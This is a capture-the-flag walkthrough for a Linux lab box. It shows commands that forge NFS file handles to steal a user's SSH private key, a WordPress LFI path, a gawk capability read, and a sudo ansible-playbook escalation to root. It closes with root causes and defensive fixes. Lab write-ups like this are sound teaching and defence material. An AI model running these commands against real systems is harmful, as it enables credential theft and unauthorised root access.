# Wordplay (Medium) - Linux

**HackSmarter lab:** https://www.hacksmarter.org/courses/e26e8323-1a48-414f-8342-ecea9be70d84/take

> **Fast path:** an NFS export without `subtree_check` lets a client forge file handles and read *any* file on the box - including martin's SSH key - skipping the WordPress stage entirely. Then a NOPASSWD `ansible-playbook` sudo rule is root.
> Flags are per-deployment; the scored answer is the root flag.

## Recon

`22` SSH, `80` Apache/WordPress, `111`+`2049` NFS. `showmount -e $T` shows one export:

```
/var/nfs/documents *
```

## The shortcut: NFS root-escape (missing subtree_check)

NFSv3 trusts client-supplied file handles. An export without `subtree_check` doesn't verify that a handle stays inside the exported subtree, so a client can forge a handle for inode 2 (the filesystem root) and walk out of `/var/nfs/documents` to read the whole disk. `netexec` automates it:

```
$ nxc nfs $T                                   # -> (root escape:True)
$ nxc nfs $T --get-file /home/martin/.ssh/id_rsa martin.key
# File successfully downloaded ... -----BEGIN OPENSSH PRIVATE KEY-----
```

The key is an unencrypted ed25519 key (no cracking):

```
$ chmod 600 martin.key && ssh -i martin.key martin@$T       # foothold; user marker on the desktop
```

(The intended "Path A" instead chains the Post Slides plugin LFI with a PHP payload dropped on the world-writable NFS export - include it via the `skin` shortcode - for `www-data`, then `getcap -r / 2>/dev/null` finds `/usr/bin/gawk cap_dac_read_search=ep` and `gawk '//' /home/martin/.ssh/id_rsa` reads the same key. The NFS root-escape is just faster.)

## Root: NOPASSWD ansible-playbook

```
$ ssh -i martin.key martin@$T
$ sudo -l
  (root) NOPASSWD: /usr/bin/ansible-playbook
```

Any sudo-allowed tool that runs user-supplied code is root. A localhost playbook reads the flag (or makes a setuid bash):

```yaml
- hosts: localhost
  connection: local
  tasks:
    - shell: cat /root/root.txt
      register: r
    - debug: msg={{ r.stdout }}
```

```
$ sudo /usr/bin/ansible-playbook evil.yml        # -> prints /root/root.txt (root flag)
```

## Why it works / root cause

- **`no_subtree_check` on an NFS export = arbitrary file read for any client on the network.** The export was meant to share `/var/nfs/documents`; without subtree checking, a forged handle reads `/root`, `/home/*/.ssh`, `/etc/shadow`.
- **`cap_dac_read_search` on `gawk`** is the same arbitrary-read primitive locally - caps are an often-missed SUID alternative; always `getcap -r /`.
- **NOPASSWD sudo on `ansible-playbook`** (or python, vim, tar, find, awk...) is root by design - these execute arbitrary code.

## Defence

- Always set `subtree_check` (or better, `no_subtree_check` only on a dedicated, isolated export) and `root_squash`; restrict the export to specific hosts, never `*`.
- Audit file capabilities (`getcap -r /`) - remove `cap_dac_read_search`/`cap_setuid` from general-purpose interpreters.
- Never grant NOPASSWD sudo on an interpreter/automation tool; scope sudo to exact, non-code-executing commands.
